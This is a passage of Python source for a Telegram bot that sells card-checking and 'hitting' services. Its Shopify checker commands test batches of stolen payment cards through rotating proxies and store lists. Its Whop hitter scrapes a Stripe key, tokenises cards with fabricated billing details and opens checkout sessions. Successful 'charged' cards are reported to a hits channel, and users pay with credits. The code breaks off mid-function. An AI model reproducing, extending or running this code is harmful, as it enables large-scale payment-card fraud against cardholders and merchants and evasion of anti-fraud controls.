    uid = user["user_id"]
    name = html.escape(user["name"] or "User")
    access = "Premium" if (user["plan"] in ("Premium", "Owner") or is_admin(uid)) else "Trial"
    credits = "∞" if is_admin(uid) else f"{user['credits']} cr"

    text = (
        f"⚡ <b>{html.escape(BOT_NAME)}</b>  <code>{SHARED_WORKERS}x ONLINE</code>\n"
        f"{DIVIDER}\n"
        f"<b>Operator</b> <a href='tg://user?id={uid}'>{name}</a>\n"
        f"<b>Tier</b>     <code>{access}</code>  ·  <b>Balance</b> <code>{credits}</code>\n"
        f"<b>Window</b>   <code>${LOW_AMOUNT_MIN:.0f}.00 – ${LOW_AMOUNT_MAX:.0f}.00</code>\n"
        f"{DIVIDER}\n"
        f"{_footer_html()}"
    )

    buttons = [
        [Button.inline("Checker", b"menu_checker"), Button.inline("Hitter", b"menu_hitter")],
        [Button.inline("Tools", b"menu_tools"), Button.inline("Plans & Credits", b"menu_buy")]
    ]
    if is_admin(uid):
        buttons.append([Button.inline("Admin Console", b"adm_home")])
    return text, buttons


@client.on(events.NewMessage(pattern=r"(?i)^[/.]start$"))
async def start_handler(event):
    user = await guard_user(event, enforce_join=True)
    if not user:
        return
    text, buttons = build_start_ui(user)
    await event.reply(text, buttons=buttons, parse_mode="html", link_preview=False)


@client.on(events.CallbackQuery(data=b"verify_force_join"))
async def cb_verify_force_join(event):
    uid = event.sender_id
    VERIFIED_JOINERS.add(uid)
    user = await guard_user(event, enforce_join=False)
    if not user:
        return
    text, buttons = build_start_ui(user)
    await safe_edit(event, text, buttons=buttons, parse_mode="html", link_preview=False, fallback_chat_id=event.chat_id)
    await event.answer("Welcome! Terminal unlocked.", alert=False)


@client.on(events.CallbackQuery(data=b"menu_main"))
async def cb_menu_main(event):
    user = await guard_user(event, enforce_join=False)
    if not user:
        return
    text, buttons = build_start_ui(user)
    await safe_edit(event, text, buttons=buttons, parse_mode="html", link_preview=False, fallback_chat_id=event.chat_id)
    await event.answer()


@client.on(events.CallbackQuery(data=b"menu_checker"))
async def cb_menu_checker(event):
    text = (
        f"<b>Checker Modules</b> · <code>{html.escape(BOT_NAME)}</code>\n"
        f"{DIVIDER}\n"
        f"Choose a gateway engine below.\n"
        f"{DIVIDER}\n"
        f"{_footer_html()}"
    )
    buttons = [[Button.inline("Shopify Engine", b"menu_checker_shopify")], [Button.inline("← Back", b"menu_main")]]
    await safe_edit(event, text, buttons=buttons, parse_mode="html", link_preview=False, fallback_chat_id=event.chat_id)
    await event.answer()


@client.on(events.CallbackQuery(data=b"menu_checker_shopify"))
async def cb_menu_checker_shopify(event):
    text = (
        f"<b>Shopify Gateway</b> · <code>${LOW_AMOUNT_MIN:.0f}–${LOW_AMOUNT_MAX:.0f}</code>\n"
        f"{DIVIDER}\n"
        f"<code>/sh cc|mm|yy/yyyy|cvv</code>\n"
        f"<i>Single card check · 1 credit</i>\n\n"
        f"<code>/sp</code> <i>(text or reply)</i>\n"
        f"<i>Fast inline scan · up to {SP_MAX_LIMIT} cards</i>\n\n"
        f"<code>/msh</code> <i>(reply to cards or .txt)</i>\n"
        f"<i>Mass concurrent run · up to {MSH_LIMIT} cards</i>\n"
        f"{DIVIDER}\n"
        f"{_footer_html()}"
    )
    buttons = [[Button.inline("← Back", b"menu_checker")]]
    await safe_edit(event, text, buttons=buttons, parse_mode="html", link_preview=False, fallback_chat_id=event.chat_id)
    await event.answer()


@client.on(events.CallbackQuery(data=b"menu_hitter"))
async def cb_menu_hitter(event):
    text = (
        f"<b>Hitter Modules</b> · <code>{html.escape(BOT_NAME)}</code>\n"
        f"{DIVIDER}\n"
        f"Select a checkout module to inspect usage.\n"
        f"{DIVIDER}\n"
        f"{_footer_html()}"
    )
    buttons = [[Button.inline("Whop Checkout", b"menu_hitter_whop")], [Button.inline("← Back", b"menu_main")]]
    await safe_edit(event, text, buttons=buttons, parse_mode="html", link_preview=False, fallback_chat_id=event.chat_id)
    await event.answer()


@client.on(events.CallbackQuery(data=b"menu_hitter_whop"))
async def cb_menu_hitter_whop(event):
    text = (
        f"<b>Whop Checkout Hitter</b>\n"
        f"{DIVIDER}\n"
        f"<code>/hit https://whop.com/checkout/plan_xxx cc|mm|yy|cvv</code>\n"
        f"<i>Or reply to cards with</i> <code>/hit [checkout_url]</code>\n\n"
        f"<b>Limits</b>  <code>{WHOP_USER_LIMIT} user</code> · <code>{WHOP_ADMIN_LIMIT} admin</code>\n"
        f"{DIVIDER}\n"
        f"{_footer_html()}"
    )
    buttons = [[Button.inline("← Back", b"menu_hitter")]]
    await safe_edit(event, text, buttons=buttons, parse_mode="html", link_preview=False, fallback_chat_id=event.chat_id)
    await event.answer()


@client.on(events.CallbackQuery(data=b"menu_buy"))
async def cb_menu_buy(event):
    buttons = [[Button.inline("← Back", b"menu_main")]]
    await safe_edit(
        event,
        f"<b>Plans &amp; Credits</b>\n{DIVIDER}\n{PLANS_TEXT}\n{DIVIDER}\n{_footer_html()}",
        buttons=buttons,
        parse_mode="html",
        link_preview=False,
        fallback_chat_id=event.chat_id
    )
    await event.answer()


@client.on(events.CallbackQuery(data=b"menu_tools"))
async def cb_menu_tools(event):
    text = (
        f"<b>Utilities</b> · <code>{html.escape(BOT_NAME)}</code>\n"
        f"{DIVIDER}\n"
        f"Card hygiene and file chunking tools.\n"
        f"{DIVIDER}\n"
        f"{_footer_html()}"
    )
    buttons = [[Button.inline("Cleaner (/f)", b"menu_tool_clean"), Button.inline("Splitter (/split)", b"menu_tool_split")], [Button.inline("← Back", b"menu_main")]]
    await safe_edit(event, text, buttons=buttons, parse_mode="html", link_preview=False, fallback_chat_id=event.chat_id)
    await event.answer()


@client.on(events.CallbackQuery(data=b"menu_tool_clean"))
async def cb_menu_tool_clean(event):
    text = (
        f"<b>Card Cleaner</b> · <code>/f</code>\n"
        f"{DIVIDER}\n"
        f"Filters out expired cards and invalid Luhn numbers.\n"
        f"Reply to text or a <code>.txt</code> file with <code>/f</code>.\n"
        f"{DIVIDER}\n"
        f"{_footer_html()}"
    )
    buttons = [[Button.inline("← Back", b"menu_tools")]]
    await safe_edit(event, text, buttons=buttons, parse_mode="html", link_preview=False, fallback_chat_id=event.chat_id)
    await event.answer()


@client.on(events.CallbackQuery(data=b"menu_tool_split"))
async def cb_menu_tool_split(event):
    text = (
        f"<b>File Splitter</b> · <code>/split</code>\n"
        f"{DIVIDER}\n"
        f"Run <code>/split</code>, attach a <code>.txt</code> file, then set the line count per part.\n"
        f"{DIVIDER}\n"
        f"{_footer_html()}"
    )
    buttons = [[Button.inline("← Back", b"menu_tools")]]
    await safe_edit(event, text, buttons=buttons, parse_mode="html", link_preview=False, fallback_chat_id=event.chat_id)
    await event.answer()


# ====================== /cmds ======================
@client.on(events.NewMessage(pattern=r"(?i)^[/.]cmds$"))
async def cmds_handler(event):
    user = await guard_user(event)
    if not user:
        return
    text = (
        f"<b>Command Reference</b> · <code>{html.escape(BOT_NAME)}</code>\n{DIVIDER}\n"
        f"<b>Checker</b> <code>${LOW_AMOUNT_MIN:.0f}–${LOW_AMOUNT_MAX:.0f}</code>\n"
        f"<code>/sh</code>  <i>Single check (1 credit)</i>\n"
        f"<code>/sp</code>  <i>Fast scan (max {SP_MAX_LIMIT})</i>\n"
        f"<code>/msh</code> <i>Mass Shopify (max {MSH_LIMIT})</i>\n\n"
        f"<b>Hitter</b>\n"
        f"<code>/hit [url] [cc]</code> <i>Whop checkout runner</i>\n\n"
        f"<b>Tools &amp; Keys</b>\n"
        f"<code>/f</code> · <code>/split</code> · <code>/claim [code]</code> · <code>/redeem [key]</code>\n{DIVIDER}\n"
        f"{_footer_html()}"
    )
    await event.reply(text, parse_mode="html", link_preview=False)


# ====================== /sh (SINGLE CHECK) ======================
@client.on(events.NewMessage(pattern=r"(?i)^[/.]sh\b"))
async def sh_handler(event):
    user = await guard_user(event)
    if not user:
        return
    uid = event.sender_id
    raw = re.sub(r"^[/.]sh\s*", "", event.raw_text, flags=re.IGNORECASE).strip()
    if not raw and event.is_reply:
        rm = await event.get_reply_message()
        if rm and rm.text:
            raw = rm.text
    cards = extract_cards(raw)
    if not cards:
        return await event.reply(f"⚠️ <b><i>Usage —</i></b> <code>/sh cc|mm|yy/yyyy|cvv</code>", parse_mode="html")
    card = cards[0]
    if not get_api_urls():
        return await event.reply(f"❌ <b><i>No API set! Use</i></b> <code>/setapi url</code> <b><i>or</i></b> <code>/addapi url</code>.", parse_mode="html")
    sites, proxies = load_sites(), load_proxies()
    if not sites:
        return await event.reply(f"❌ <b><i>No sites loaded. Use</i></b> <code>/addsite</code>.", parse_mode="html")
    if not proxies:
        return await event.reply(f"❌ <b><i>No proxies loaded. Use</i></b> <code>/addproxy</code>.", parse_mode="html")

    if not is_admin(uid):
        if not await deduct_credit(uid, 1):
            return await event.reply(
                f"❌ <b><i>Insufficient Credits! Contact</i></b> <a href='{OWNER_LINK}'><b><i>{html.escape(OWNER_USERNAME)}</i></b></a>.",
                parse_mode="html",
                link_preview=False
            )

    wait_msg = None
    if time.time() >= _EDIT_FLOOD_UNTIL:
        wait_msg = await event.reply(
            f"⚡ <b><i>CHECKING...</i></b>\n{DIVIDER}\n💳 <code>{card}</code>\n{DIVIDER}\n{_footer_html()}",
            parse_mode="html",
            link_preview=False
        )

    async with _make_fast_session(24.0) as session:
        bin_task = asyncio.create_task(get_bin_info(card.split("|")[0]))
        res = await check_shopify_card(session, card, sites, proxies, max_retries=5, prefer_low_amount=False)
        bi = await bin_task

    status = res.get("Status", "Declined")
    gw = res.get("Gateway", "Shopify Payments")
    resp = res.get("Response", "Unknown")
    price = res.get("Price", "$3.50")
    curr = res.get("Currency", "USD")

    out = format_card_result_ui(status, card, gw, resp, price, curr, bi, user)
    if wait_msg is not None:
        await safe_edit(
            wait_msg,
            out,
            parse_mode="html",
            link_preview=False,
            fallback_chat_id=event.chat_id,
            fallback_reply_to=event.id,
        )
    else:
        await event.reply(out, parse_mode="html", link_preview=False)

    if status in ("Charged", "Approved") and HITS_CHANNEL_ID:
        try:
            group_hit = format_hits_channel_log(status, gw, resp, price, curr, user)
            await client.send_message(HITS_CHANNEL_ID, group_hit, parse_mode="html", link_preview=False)
        except Exception:
            pass


# ====================== /sp (FAST INLINE $1-$10 CHECK) ======================
@client.on(events.NewMessage(pattern=r"(?i)^[/.]sp\b"))
async def sp_handler(event):
    user = await guard_user(event)
    if not user:
        return
    uid = event.sender_id
    raw = re.sub(r"^[/.]sp\s*", "", event.raw_text, flags=re.IGNORECASE).strip()
    if event.is_reply:
        rm = await event.get_reply_message()
        if rm:
            if rm.document:
                fp = await rm.download_media()
                try:
                    if fp and os.path.exists(fp):
                        async with aiofiles.open(fp, "r", encoding="utf-8", errors="ignore") as f:
                            raw += "\n" + await f.read()
                finally:
                    if fp and os.path.exists(fp):
                        os.remove(fp)
            elif rm.text:
                raw += "\n" + rm.text
    cards = extract_cards(raw)
    if not cards:
        return await event.reply(f"⚠️ <b><i>Usage —</i></b> <code>/sp cc|mm|yy|cvv</code> <b><i>(up to {SP_MAX_LIMIT} CCs)</i></b>", parse_mode="html")
    cards = cards[:SP_MAX_LIMIT]
    if not get_api_urls():
        return await event.reply(f"❌ <b><i>No API set! Use</i></b> <code>/setapi url</code> <b><i>or</i></b> <code>/addapi url</code>.", parse_mode="html")
    sites, proxies = load_sites(), load_proxies()
    if not sites or not proxies:
        return await event.reply(f"❌ <b><i>Sites or proxies pool is empty!</i></b>", parse_mode="html")

    if not is_admin(uid):
        if user["credits"] < len(cards):
            return await event.reply(f"❌ <b><i>Need {len(cards)} credits! Balance —</i></b> <code>{user['credits']}</code>.", parse_mode="html")
        await deduct_credit(uid, len(cards))

    workers_n = min(SHARED_WORKERS, SP_WORKERS or SHARED_WORKERS)
    msg = None
    if time.time() >= _EDIT_FLOOD_UNTIL:
        msg = await event.reply(
            f"<b>Fast Scan</b> · <code>{len(cards)} cards</code> · <code>${LOW_AMOUNT_MIN:.0f}–${LOW_AMOUNT_MAX:.0f}</code>\n{DIVIDER}\nRunning on <code>{workers_n}</code> threads...\n{DIVIDER}\n{_footer_html()}",
            parse_mode="html",
            link_preview=False
        )
    results, start_t = [], time.time()
    sem = asyncio.Semaphore(workers_n)

    async with _make_fast_session(24.0) as session:
        async def _worker(c):
            async with sem:
                res = await check_shopify_card(session, c, sites, proxies, max_retries=5, prefer_low_amount=True)
                st = res.get("Status", "Declined")
                resp_raw = res.get("Response", "Unknown")
                resp = re.sub(r"\s*\|\s*API[-_]?\w*", "", resp_raw, flags=re.IGNORECASE).strip() or "Unknown"
                price = res.get("Price", "$3.50")
                curr = res.get("Currency", "USD")
                gw = res.get("Gateway", "Shopify Payments")
                if st == "Charged":
                    tag = "💎 Charged"
                elif st == "Approved":
                    tag = "✅ Approved"
                elif st == "Declined":
                    tag = "❌ Declined"
                else:
                    tag = "⚠️ Error"
                results.append(
                    f"<code>{c}</code>\n"
                    f"<b>{tag}</b> · <code>{html.escape(price)} {html.escape(curr)}</code> · <code>{html.escape(resp)}</code>"
                )
                if st in ("Charged", "Approved") and HITS_CHANNEL_ID:
                    try:
                        group_hit = format_hits_channel_log(st, gw, resp, price, curr, user)
                        await client.send_message(HITS_CHANNEL_ID, group_hit, parse_mode="html", link_preview=False)
                    except Exception:
                        pass
        await asyncio.gather(*[_worker(c) for c in cards])

    elapsed = round(time.time() - start_t, 2)
    body = f"\n{SUB_DIV}\n".join(results)
    final_text = (
        f"<b>Scan Complete</b> · <code>{len(results)}/{len(cards)}</code> · <code>${LOW_AMOUNT_MIN:.0f}–${LOW_AMOUNT_MAX:.0f}</code>\n"
        f"{DIVIDER}\n{body}\n{DIVIDER}\n"
        f"<code>{elapsed}s</code> · {_footer_html()}"
    )
    if msg is not None:
        await safe_edit(
            msg,
            final_text[:4096],
            parse_mode="html",
            link_preview=False,
            fallback_chat_id=event.chat_id,
            fallback_reply_to=event.id,
        )
    else:
        await event.reply(final_text[:4096], parse_mode="html", link_preview=False)


# ====================== /msh REPORT & $1-$10 MASS CHECKER ======================
def build_msh_report_text(session_id: str, user: dict, records: list, elapsed: float) -> str:
    charged_recs = [r for r in records if r["status"] == "Charged"]
    approved_recs = [r for r in records if r["status"] == "Approved"]
    declined_recs = [r for r in records if r["status"] == "Declined"]
    error_recs = [r for r in records if r["status"] not in ("Charged", "Approved", "Declined")]

    def _fmt_item(r):
        resp_clean = re.sub(r"\s*\|\s*API[-_]?\w*", "", str(r.get("response") or ""), flags=re.IGNORECASE).strip()
        site_txt = f" | Site: {r['site']}" if r.get("site") and r["site"] != "-" else ""
        return (
            f"Card   : {r['card']}\n"
            f"Status : {r['status'].upper()} | Resp: {resp_clean}{site_txt}\n"
            f"Gate   : {r['gateway']} → {r['amount'] or '$3.50'} {r.get('currency', 'USD')}\n"
            f"{SUB_DIV}"
        )

    lines = [
        f"=== {BOT_NAME} RANGE (${LOW_AMOUNT_MIN:.0f}-${LOW_AMOUNT_MAX:.0f}) MSH REPORT ===",
        f"Session ID : {session_id}",
        f"User       : {user['name']} ({user['user_id']})",
        f"Took       : {elapsed}s",
        f"Total: {len(records)} | Charged: {len(charged_recs)} | Approved: {len(approved_recs)} | Declined: {len(declined_recs)} | Errors: {len(error_recs)}",
        "=" * 36, "", f"[CHARGED ({len(charged_recs)})]", "=" * 36
    ]
    lines.extend(_fmt_item(r) for r in charged_recs) if charged_recs else lines.append("None")
    lines.extend(["", f"[APPROVED ({len(approved_recs)})]", "=" * 36])
    lines.extend(_fmt_item(r) for r in approved_recs) if approved_recs else lines.append("None")
    lines.extend(["", f"[DECLINED ({len(declined_recs)})]", "=" * 36])
    lines.extend(_fmt_item(r) for r in declined_recs) if declined_recs else lines.append("None")
    if error_recs:
        lines.extend(["", f"[ERRORS ({len(error_recs)})]", "=" * 36])
        lines.extend(_fmt_item(r) for r in error_recs)
    return "\n".join(lines)


def _format_msh_live_text(
    checked: int,
    total: int,
    charged: int,
    approved: int,
    declined: int,
    errors: int,
    elapsed: float,
    session_id: str,
    user: dict,
    done: bool = False,
) -> str:
    st_head = "<b>Completed</b>" if done else f"<b>Running</b> · <code>${LOW_AMOUNT_MIN:.0f}–${LOW_AMOUNT_MAX:.0f}</code>"
    uname = html.escape(user.get("username") or user.get("name") or "User")
    role_badge = _user_role_badge(user.get("user_id", 0), user.get("plan", "Trial"))
    pct = int((checked / total) * 100) if total > 0 else 0
    filled = max(0, min(10, pct // 10))
    bar = "▰" * filled + "▱" * (10 - filled)
    return (
        f"<b>Mass Shopify</b> · {st_head}\n"
        f"{DIVIDER}\n"
        f"<code>{bar}</code> <b>{pct}%</b> (<code>{checked}/{total}</code>)\n"
        f"{SUB_DIV}\n"
        f"💎 Charged  <code>{charged}</code>   ✅ Approved <code>{approved}</code>\n"
        f"❌ Declined <code>{declined}</code>   ⚠️ Errors   <code>{errors}</code>\n"
        f"{DIVIDER}\n"
        f"<code>{elapsed}s</code> · <a href='tg://user?id={user.get('user_id', 0)}'>{uname}</a> <code>{role_badge}</code>\n"
        f"{_footer_html()}"
    )


@client.on(events.NewMessage(pattern=r"(?i)^[/.]msh\b"))
async def msh_handler(event):
    user = await guard_user(event)
    if not user:
        return
    uid = event.sender_id
    if not await is_premium(uid) and not is_admin(uid):
        return await event.reply(
            f"🔒 <b><i>Premium Required! Contact</i></b> <a href='{OWNER_LINK}'><b><i>{html.escape(OWNER_USERNAME)}</i></b></a>.",
            parse_mode="html",
            link_preview=False
        )
    raw = re.sub(r"^[/.]msh\s*", "", event.raw_text, flags=re.IGNORECASE).strip()
    if event.is_reply:
        rm = await event.get_reply_message()
        if rm:
            if rm.document:
                fp = await rm.download_media()
                try:
                    if fp and os.path.exists(fp):
                        async with aiofiles.open(fp, "r", encoding="utf-8", errors="ignore") as f:
                            raw += "\n" + await f.read()
                finally:
                    if fp and os.path.exists(fp):
                        os.remove(fp)
            elif rm.text:
                raw += "\n" + rm.text
    cards = extract_cards(raw)
    if not cards:
        return await event.reply(f"⚠️ <b><i>Reply to CCs or a .txt file with</i></b> <code>/msh</code>", parse_mode="html")
    if len(cards) > MSH_LIMIT:
        cards = cards[:MSH_LIMIT]

    if len(cards) >= 2 and not is_admin(uid):
        bins, cvvs = {c.split("|")[0][:6] for c in cards}, {c.split("|")[3] for c in cards}
        if len(cvvs) == 1:
            await set_banned(uid, 1)
            return await event.reply(f"🚫 <b><i>BANNED — Identical CVV detected (</i></b><code>{list(cvvs)[0]}</code><b><i>).</i></b>", parse_mode="html")
        if len(bins) == 1:
            return await event.reply(f"<b><i>first 6 digit of all cc is same could be gen I ain't checking this shit</i></b>", parse_mode="html")

    if not get_api_urls():
        return await event.reply(f"❌ <b><i>No API set! Use</i></b> <code>/setapi url</code> <b><i>or</i></b> <code>/addapi url</code>.", parse_mode="html")
    sites, proxies = load_sites(), load_proxies()
    if not sites or not proxies:
        return await event.reply(f"❌ <b><i>Sites or proxies pool is empty!</i></b>", parse_mode="html")

    if not is_admin(uid):
        if user["credits"] < len(cards):
            return await event.reply(f"❌ <b><i>Need {len(cards)} credits! Balance —</i></b> <code>{user['credits']}</code>.", parse_mode="html")

    session_id = uuid.uuid4().hex[:8].upper()
    ACTIVE_MSH[session_id] = {"stopped": False, "user_id": uid}

    init_txt = _format_msh_live_text(0, len(cards), 0, 0, 0, 0, 0.0, session_id, user, done=False)
    status_msg = None
    if time.time() >= _EDIT_FLOOD_UNTIL:
        status_msg = await event.reply(
            init_txt,
            buttons=[[Button.inline("🛑 Stop Scan", f"msh_stop:{session_id}".encode())]],
            parse_mode="html",
            link_preview=False
        )
    asyncio.create_task(_run_msh_worker(event, status_msg, cards, sites, proxies, session_id, user))


@client.on(events.CallbackQuery(pattern=rb"^msh_stop:(.+)$"))
async def cb_msh_stop(event):
    sid = event.pattern_match.group(1).decode()
    proc = ACTIVE_MSH.get(sid)
    if not proc:
        return await event.answer("Session finished.", alert=True)
    if event.sender_id != proc["user_id"] and not is_admin(event.sender_id):
        return await event.answer("Not your session!", alert=True)
    proc["stopped"] = True
    await event.answer("Stopping scan...")


async def _run_msh_worker(event, status_msg, cards, sites, proxies, session_id, user):
    uid, total = user["user_id"], len(cards)
    checked = approved = charged = declined = errors = 0
    records, start_t = [], time.time()
    sem = asyncio.Semaphore(min(SHARED_WORKERS, MSH_WORKERS or SHARED_WORKERS))

    def is_stopped():
        p = ACTIVE_MSH.get(session_id)
        return not p or p.get("stopped", False)

    async def ui_updater():
        while not is_stopped():
            await asyncio.sleep(3.5)
            if status_msg is None or time.time() < _EDIT_FLOOD_UNTIL:
                continue
            elapsed = round(time.time() - start_t, 1)
            txt = _format_msh_live_text(checked, total, charged, approved, declined, errors, elapsed, session_id, user, done=False)
            await safe_edit(
                status_msg,
                txt,
                buttons=[[Button.inline("🛑 Stop Scan", f"msh_stop:{session_id}".encode())]],
                parse_mode="html",
                link_preview=False
            )

    ui_task = asyncio.create_task(ui_updater())
    async with _make_fast_session(24.0) as session:
        async def check_one(card):
            nonlocal checked, approved, charged, declined, errors
            if is_stopped():
                return
            async with sem:
                if is_stopped():
                    return
                res = await check_shopify_card(session, card, sites, proxies, max_retries=5, prefer_low_amount=True)
                if is_stopped():
                    return
                st = res.get("Status", "Declined")
                resp = res.get("Response", "Unknown")
                gw = res.get("Gateway", "Shopify Payments")
                price = res.get("Price", "$3.50")
                curr = res.get("Currency", "USD")
                site = res.get("site", "-")

                if not is_admin(uid) and st in ("Charged", "Approved", "Declined"):
                    await deduct_credit(uid, 1)

                checked += 1
                records.append({
                    "card": card,
                    "status": st,
                    "response": resp,
                    "site": site,
                    "gateway": gw,
                    "amount": price,
                    "currency": curr,
                })

                if st == "Charged":
                    charged += 1
                    bi = await get_bin_info(card.split("|")[0])
                    hit_text = format_card_result_ui("Charged", card, gw, resp, price, curr, bi, user)
                    await client.send_message(event.chat_id, hit_text, parse_mode="html", link_preview=False)
                    if HITS_CHANNEL_ID:
                        try:
                            group_hit = format_hits_channel_log("Charged", gw, resp, price, curr, user)
                            await client.send_message(HITS_CHANNEL_ID, group_hit, parse_mode="html", link_preview=False)
                        except Exception:
                            pass
                elif st == "Approved":
                    approved += 1
                    bi = await get_bin_info(card.split("|")[0])
                    hit_text = format_card_result_ui("Approved", card, gw, resp, price, curr, bi, user)
                    await client.send_message(event.chat_id, hit_text, parse_mode="html", link_preview=False)
                    if HITS_CHANNEL_ID:
                        try:
                            group_hit = format_hits_channel_log("Approved", gw, resp, price, curr, user)
                            await client.send_message(HITS_CHANNEL_ID, group_hit, parse_mode="html", link_preview=False)
                        except Exception:
                            pass
                elif st == "SiteError":
                    errors += 1
                else:
                    declined += 1

        await asyncio.gather(*[check_one(c) for c in cards])

    ACTIVE_MSH.pop(session_id, None)
    ui_task.cancel()
    elapsed = round(time.time() - start_t, 1)
    final_txt = _format_msh_live_text(checked, total, charged, approved, declined, errors, elapsed, session_id, user, done=True)
    if status_msg is not None:
        await safe_edit(
            status_msg,
            final_txt,
            parse_mode="html",
            link_preview=False,
            fallback_chat_id=event.chat_id,
            fallback_reply_to=event.id,
        )
    else:
        await event.reply(final_txt, parse_mode="html", link_preview=False)

    if records:
        report_fn = f"VORTEX_msh_{session_id}.txt"
        report_content = build_msh_report_text(session_id, user, records, elapsed)
        async with aiofiles.open(report_fn, "w", encoding="utf-8") as f:
            await f.write(report_content)
        try:
            await client.send_file(event.chat_id, report_fn, caption=f"📄 <b><i>{html.escape(BOT_NAME)} // MSH REPORT</i></b> (<code>{len(records)} CCs</code>)", parse_mode="html")
        finally:
            if os.path.exists(report_fn):
                os.remove(report_fn)


# ====================== WHOP HITTER (/hit) ======================
FIRST_NAMES = ["James", "John", "Robert", "Michael", "William", "David", "Richard", "Joseph", "Thomas", "Daniel"]
LAST_NAMES = ["Smith", "Johnson", "Williams", "Brown", "Jones", "Miller", "Davis", "Garcia", "Wilson", "Taylor"]
STREETS = ["Main St", "First St", "Park Ave", "Washington St", "Oak St", "Maple Ave", "Broadway"]
STATE_ZIPS = {"NY": "10001", "CA": "90210", "TX": "75001", "FL": "33101", "IL": "60601"}
STATE_CITY = {"NY": "New York", "CA": "Los Angeles", "TX": "Dallas", "FL": "Miami", "IL": "Chicago"}
WHOP_UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36"


def _whop_extract_dynamic(html_text: str, url: str = ""):
    plan_id, account_id = None, None
    if url:
        for part in urlparse(url).path.strip("/").split("/"):
            if part.startswith("plan_"):
                plan_id = part
                break
    try:
        nd_match = re.search(r'<script id="__NEXT_DATA__" type="application/json">(.*?)</script>', html_text, re.DOTALL)
        if nd_match:
            nd_str = json.dumps(json.loads(nd_match.group(1)))
            if not plan_id:
                pm = re.search(r'"(plan_[a-zA-Z0-9]+)"', nd_str)
                if pm:
                    plan_id = pm.group(1)
            am = re.search(r'"(biz_[a-zA-Z0-9]+)"', nd_str)
            if am:
                account_id = am.group(1)
    except Exception:
        pass
    if not plan_id:
        pm = re.search(r'"(plan_[a-zA-Z0-9]+)"', html_text)
        if pm:
            plan_id = pm.group(1)
    if not account_id:
        am = re.search(r'"(biz_[a-zA-Z0-9]+)"', html_text)
        if am:
            account_id = am.group(1)
    return plan_id, account_id


def _whop_req_retry(session, method: str, url: str, proxy_pool: list, max_retries: int = 3, **kwargs):
    last_err = None
    kwargs["verify"] = False
    kwargs.setdefault("timeout", 20)
    for attempt in range(max_retries):
        try:
            return session.request(method, url, **kwargs)
        except Exception as e:
            last_err = e
            if attempt < max_retries - 1 and proxy_pool:
                np = random.choice(proxy_pool)["url"]
                kwargs["proxies"] = {"http": np, "https": np}
    if last_err:
        raise last_err
    return None


async def process_whop_checkout(url: str, cc: dict, proxy_url: str, proxy_pool: list) -> dict:
    try:
        from curl_cffi import requests as curl_requests
    except ImportError:
        return {"success": False, "message": "curl_cffi not installed", "amount": 0, "currency": "USD"}
    session = curl_requests.Session(impersonate="chrome120")
    proxies = {"http": proxy_url, "https": proxy_url}
    wuid, ajs_id, whop_anon, ssk = f"wuid_{uuid.uuid4().hex[:16]}", str(uuid.uuid4()), str(uuid.uuid4()), str(uuid.uuid4())
    affiliate = parse_qs(urlparse(url).query).get("a", [""])[0]
    amount, currency = 0.0, "USD"
    try:
        for k, v in {"_wuid": wuid, "ajs_anonymous_id": ajs_id, "whop_anonymous_id": whop_anon, "whop-core.ssk": ssk}.items():
            session.cookies.set(k, v, domain="whop.com")
        r1 = await asyncio.to_thread(_whop_req_retry, session, "GET", url, proxy_pool, headers={"accept": "text/html,*/*", "user-agent": WHOP_UA}, proxies=proxies, timeout=10)
        html_text = r1.text if r1 else ""
        plan_id, account_id = _whop_extract_dynamic(html_text, url=url)
        if not plan_id:
            return {"success": False, "message": "Plan ID not found", "amount": 0, "currency": "USD"}
        pk_match = re.search(r"pk_(?:live|test)_[a-zA-Z0-9]{20,}", html_text.replace("\\", ""))
        stripe_key = pk_match.group(0) if pk_match else ""
        if not stripe_key:
            js_urls = re.findall(r'src=["\'](https?://[^"\']*whop[^"\']*\.js[^"\']*)["\']', html_text)
            if not js_urls:
                rel_js = re.findall(r'src=["\'](/[^"\']*\.js[^"\']*)["\']', html_text)
                js_urls = [f"https://whop.com{p}" for p in rel_js[:6]]
            for js_u in js_urls[:6]:
                try:
                    r_js = await asyncio.to_thread(_whop_req_retry, session, "GET", js_u, proxy_pool, headers={"user-agent": WHOP_UA}, proxies=proxies, timeout=8, max_retries=2)
                    if r_js and r_js.status_code < 400:
                        m_js = re.search(r"pk_(?:live|test)_[a-zA-Z0-9]{20,}", r_js.text)
                        if m_js:
                            stripe_key = m_js.group(0)
                            break
                except Exception:
                    continue
        if not stripe_key:
            return {"success": False, "message": "Stripe publishable key not found", "amount": 0, "currency": "USD"}
        stripe_payload = {"card[number]": cc["number"], "card[exp_month]": cc["month"], "card[exp_year]": cc["year"], "card[cvc]": cc["cvv"], "card[name]": cc["name"], "card[address_line1]": cc["line1"], "card[address_city]": cc["city"], "card[address_state]": cc["state"], "card[address_zip]": cc["postal"], "card[address_country]": "US"}
        r_stripe = await asyncio.to_thread(_whop_req_retry, session, "POST", "https://api.stripe.com/v1/tokens", proxy_pool, data=stripe_payload, headers={"Authorization": f"Bearer {stripe_key}", "Content-Type": "application/x-www-form-urlencoded", "Origin": "https://whop.com"}, proxies=proxies, timeout=12)
        if not r_stripe or r_stripe.status_code >= 400:
            err_msg = "Stripe tokenization failed"
            try:
                err_msg = r_stripe.json().get("error", {}).get("message") or err_msg
            except Exception:
                pass
            return {"success": False, "message": err_msg, "amount": 0, "currency": "USD"}
        stripe_token = r_stripe.json().get("id")
        if not stripe_token:
            return {"success": False, "message": "Missing Stripe token ID", "amount": 0, "currency": "USD"}
        headers_whop = {"accept": "application/json, text/plain, */*", "content-type": "application/json", "user-agent": WHOP_UA, "x-trace-id": uuid.uuid4().hex, "referer": url, "origin": "https://whop.com"}
        payload2 = {"items": [{"plan": plan_id, "quantity": 1}], "tracking_link_ids_by_account": {}, "buyer": {"email": cc["email"], "name": cc["name"]}, "billing_details": {"email": cc["email"], "name": cc["name"]}}
        if affiliate:
            payload2["affiliate_code"] = affiliate
        r2 = await asyncio.to_thread(_whop_req_retry, session, "POST", "https://whop.com/api/v1/checkout_sessions", proxy_pool, json=payload2, headers=headers_whop, proxies=proxies, timeout=10)
        if not r2 or r2.status_code >= 400:
            return {"success": False, "message": f"Checkout session failed ({r2.status_code if r2 else 'timeout'})", "amount": 0, "currency": "USD"}
        d2 = r2.json()
        chs_id, client_secret = d2.get("id", ""), d2.get("client_secret", "")
        account_id = d2.get("seller", {}).get("id") or account_id or ""
        quote_obj = d2.get("quote", {})
        amount, currency = float(quote_obj.get("base_amount", 0) or 0), quote_obj.get("base_currency", "USD").upper()
